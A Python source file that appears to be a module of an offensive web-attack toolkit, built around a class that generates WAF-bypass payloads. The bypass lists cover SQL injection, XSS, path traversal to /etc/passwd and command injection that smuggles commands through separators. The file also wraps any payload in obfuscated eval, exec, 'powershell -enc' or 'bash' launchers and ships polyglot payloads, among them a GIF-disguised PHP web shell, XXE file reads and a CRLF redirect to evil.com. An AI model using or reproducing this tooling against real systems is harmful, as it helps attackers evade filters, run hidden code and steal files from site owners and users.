import base64
import urllib.parse
import html
import random
from typing import Dict, List

class EncodingTools:
    def __init__(self):
        self.waf_bypass_techniques = {
            "sql": self._sql_waf_bypasses(),
            "xss": self._xss_waf_bypasses(),
            "lfi": self._lfi_waf_bypasses(),
            "command": self._command_injection_bypasses()
        }
        
    async def multi_encode(self, payload: str, levels: int = 3) -> str:
        encodings = [
            ("Base64", lambda p: base64.b64encode(p.encode()).decode()),
            ("URL Encode", lambda p: urllib.parse.quote(p)),
            ("Double URL Encode", lambda p: urllib.parse.quote(urllib.parse.quote(p))),
            ("HTML Entity", lambda p: html.escape(p)),
            ("Hex", lambda p: "".join([f"\\x{ord(c):02x}" for c in p])),
            ("Unicode", lambda p: "".join([f"\\u{ord(c):04x}" for c in p])),
            ("Octal", lambda p: "".join([f"\\{ord(c):03o}" for c in p])),
        ]
        
        output = f"🔐 **Multi-Layer Encoding**\n\n**Original:**\n```\n{payload}\n```\n\n"
        
        current = payload
        for i in range(min(levels, len(encodings))):
            name, encode_func = encodings[i]
            current = encode_func(current)
            output += f"**Layer {i+1} - {name}:**\n```\n{current}\n```\n\n"
            
        return output
        
    async def waf_bypass_generator(self, attack_type: str, payload: str) -> str:
        if attack_type.lower() not in self.waf_bypass_techniques:
            return f"❌ Invalid type. Available: {', '.join(self.waf_bypass_techniques.keys())}"
            
        techniques = self.waf_bypass_techniques[attack_type.lower()]
        
        output = f"🛡️ **WAF Bypass Payloads - {attack_type.upper()}**\n\n"
        output += f"**Original Payload:**\n```\n{payload}\n```\n\n"
        
        for name, variants in techniques.items():
            output += f"**{name}:**\n"
            for variant in variants[:3]:
                modified = variant.replace("PAYLOAD", payload)
                output += f"```\n{modified}\n```\n"
            output += "\n"
            
        return output
        
    def _sql_waf_bypasses(self) -> Dict[str, List[str]]:
        return {
            "Case Variation": [
                "SeLeCt * FrOm users",
                "sELEct * fROM users",
                "UNION sElEcT 1,2,3"
            ],
            "Comment Injection": [
                "SELECT/**/password/**/FROM/**/users",
                "uni/**/on sel/**/ect 1,2,3",
                "SELECT--comment\npassword--comment\nFROM--comment\nusers"
            ],
            "Whitespace Manipulation": [
                "SELECT\t\t\tpassword\nFROM\rusers",
                "SELECT%09password%0AFROM%0Dusers",
                "UNION%0ASELECT%0A1,2,3"
            ],
            "Encoding": [
                "UNION%20SELECT%201,2,3",
                "%55%4E%49%4F%4E%20%53%45%4C%45%43%54",
                "\\x55\\x4E\\x49\\x4F\\x4E\\x20\\x53\\x45\\x4C\\x45\\x43\\x54"
            ],
            "Alternative Syntax": [
                "SELECT password FROM users WHERE id=1||1",
                "SELECT password FROM users WHERE id=1 AND 1=1",
                "SELECT * FROM users WHERE username LIKE '%admin%'"
            ],
            "Inline Comments": [
                "UN/**/ION SE/**/LECT 1,2,3",
                "1' AND 1=1--",
                "1' /*!50000AND*/ 1=1--"
            ],
            "Scientific Notation": [
                "SELECT * FROM users WHERE id=1e0",
                "SELECT * FROM users WHERE id=0x1",
                "SELECT * FROM users WHERE id=0b1"
            ]
        }
        
    def _xss_waf_bypasses(self) -> Dict[str, List[str]]:
        return {
            "Case Variation": [
                "<ScRiPt>alert(1)</ScRiPt>",
                "<sCrIpT>alert(1)</sCrIpT>",
                "<SCRIPT>alert(1)</SCRIPT>"
            ],
            "Event Handlers": [
                "<img src=x onerror=alert(1)>",
                "<svg onload=alert(1)>",
                "<body onload=alert(1)>"
            ],
            "Encoding": [
                "<script>alert(String.fromCharCode(88,83,83))</script>",
                "\\x3cscript\\x3ealert(1)\\x3c/script\\x3e",
                "%3Cscript%3Ealert(1)%3C%2Fscript%3E"
            ],
            "Alternative Tags": [
                "<img src=x onerror=alert`1`>",
                "<svg/onload=alert(1)>",
                "<iframe src=javascript:alert(1)>"
            ],
            "Bypassing Filters": [
                "<scr<script>ipt>alert(1)</scr</script>ipt>",
                "<script>al\\u0065rt(1)</script>",
                "<script>\\u0061lert(1)</script>"
            ],
            "No Space": [
                "<svg/onload=alert(1)>",
                "<img/src=x/onerror=alert(1)>",
                "<details/open/ontoggle=alert(1)>"
            ],
            "Unicode": [
                "<script>\\u0061lert(1)</script>",
                "<script>ale\\u0072t(1)</script>",
                "\\u003cscript\\u003ealert(1)\\u003c/script\\u003e"
            ]
        }
        
    def _lfi_waf_bypasses(self) -> Dict[str, List[str]]:
        return {
            "Null Byte": [
                "../../../../etc/passwd%00",
                "....//....//....//etc/passwd%00",
                "..%2f..%2f..%2fetc%2fpasswd%00"
            ],
            "Encoding": [
                "....%2f....%2f....%2fetc%2fpasswd",
                "..%252f..%252f..%252fetc%252fpasswd",
                "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"
            ],
            "Double Encoding": [
                "..%252f..%252f..%252fetc%252fpasswd",
                "....%255c....%255c....%255cetc%255cpasswd",
                "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd"
            ],
            "Path Truncation": [
                "../../../../etc/passwd............[ADD MORE DOTS]",
                "../../../../etc/passwd/.",
                "../../../../etc/passwd/./"
            ],
            "Unicode Bypass": [
                "..\\u2215..\\u2215..\\u2215etc\\u2215passwd",
                "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
                "..\\uFF0F..\\uFF0F..\\uFF0Fetc\\uFF0Fpasswd"
            ],
            "Filter Bypass": [
                "....//....//....//etc/passwd",
                "..///////..////..//////etc/passwd",
                "..\\\\..\\\\..\\\\etc\\\\passwd"
            ]
        }
        
    def _command_injection_bypasses(self) -> Dict[str, List[str]]:
        return {
            "Basic Separators": [
                "PAYLOAD; whoami",
                "PAYLOAD | whoami",
                "PAYLOAD || whoami",
                "PAYLOAD && whoami"
            ],
            "Subshell": [
                "PAYLOAD `whoami`",
                "PAYLOAD $(whoami)",
                "PAYLOAD ${whoami}"
            ],
            "Encoding": [
                "PAYLOAD;$(echo$IFS'whoami')",
                "PAYLOAD;who$()ami",
                "PAYLOAD;w\\ho\\am\\i"
            ],
            "IFS Bypass": [
                "PAYLOAD;cat${IFS}/etc/passwd",
                "PAYLOAD;cat$IFS$9/etc/passwd",
                "PAYLOAD;{cat,/etc/passwd}"
            ],
            "Wildcard": [
                "PAYLOAD;/???/??t /???/p??s??",
                "PAYLOAD;/b??/c?t /e?c/p?ss??",
                "PAYLOAD;/*in/c*t /*tc/p*wd"
            ],
            "Hex/Octal": [
                "PAYLOAD;\\x77\\x68\\x6f\\x61\\x6d\\x69",
                "PAYLOAD;\\167\\150\\157\\141\\155\\151",
                "PAYLOAD;$(printf '\\x77\\x68\\x6f\\x61\\x6d\\x69')"
            ]
        }
        
    async def generate_obfuscated_payload(self, payload: str, technique: str) -> str:
        techniques = {
            "javascript": self._obfuscate_javascript,
            "powershell": self._obfuscate_powershell,
            "python": self._obfuscate_python,
            "bash": self._obfuscate_bash
        }
        
        if technique.lower() not in techniques:
            return f"❌ Invalid technique. Available: {', '.join(techniques.keys())}"
            
        obfuscated = techniques[technique.lower()](payload)
        
        return f"""
🎭 **Obfuscated Payload - {technique.upper()}**

**Original:**
```{technique}
{payload}
```

**Obfuscated:**
```{technique}
{obfuscated}
```

**Deobfuscation:**
Will execute as original payload at runtime.
"""

    def _obfuscate_javascript(self, payload: str) -> str:
        hex_encoded = "".join([f"\\x{ord(c):02x}" for c in payload])
        return f"eval(String.fromCharCode({','.join([str(ord(c)) for c in payload])}))"
        
    def _obfuscate_powershell(self, payload: str) -> str:
        b64 = base64.b64encode(payload.encode('utf-16le')).decode()
        return f"powershell -enc {b64}"
        
    def _obfuscate_python(self, payload: str) -> str:
        b64 = base64.b64encode(payload.encode()).decode()
        return f"exec(__import__('base64').b64decode('{b64}').decode())"
        
    def _obfuscate_bash(self, payload: str) -> str:
        hex_encoded = "".join([f"\\x{ord(c):02x}" for c in payload])
        return f"echo -e \"{hex_encoded}\" | bash"
        
    async def generate_polyglot_payload(self) -> str:
        payloads = {
            "XSS + SQLi": """jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//\\x3e""",
            
            "File Upload Polyglot": """GIF89a/*<?php system($_GET['cmd']); ?>*/""",
            
            "CRLF Injection": """%0d%0aLocation:%20http://evil.com%0d%0a%0d%0a""",
            
            "XXE + SSRF": """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ELEMENT foo ANY >
<!ENTITY xxe SYSTEM "file:///etc/passwd" >]>
<foo>&xxe;</foo>""",
            
            "Template Injection": """{{7*7}}[7*7]{{7*'7'}}{{config.items()}}"""
        }
        
        output = "🎯 **Polyglot Payloads**\n\n"
        
        for name, payload in payloads.items():
            output += f"**{name}:**\n```\n{payload}\n```\n\n"
            
        return output
        
    async def charset_converter(self, text: str, charset: str) -> str:
        charsets = {
            "hex": "".join([f"\\x{ord(c):02x}" for c in text]),
            "octal": "".join([f"\\{ord(c):03o}" for c in text]),
            "unicode": "".join([f"\\u{ord(c):04x}" for c in text]),
            "url": urllib.parse.quote(text),
            "html": html.escape(text),
            "base64": base64.b64encode(text.encode()).decode(),
            "binary": " ".join([f"{ord(c):08b}" for c in text])
        }
        
        if charset.lower() not in charsets:
            return f"❌ Invalid charset. Available: {', '.join(charsets.keys())}"
            
        converted = charsets[charset.lower()]
        
        return f"""
📝 **Charset Conversion**

**Original:**
```
{text}
```

**Format:** {charset.upper()}
**Converted:**
```
{converted}
```
"""
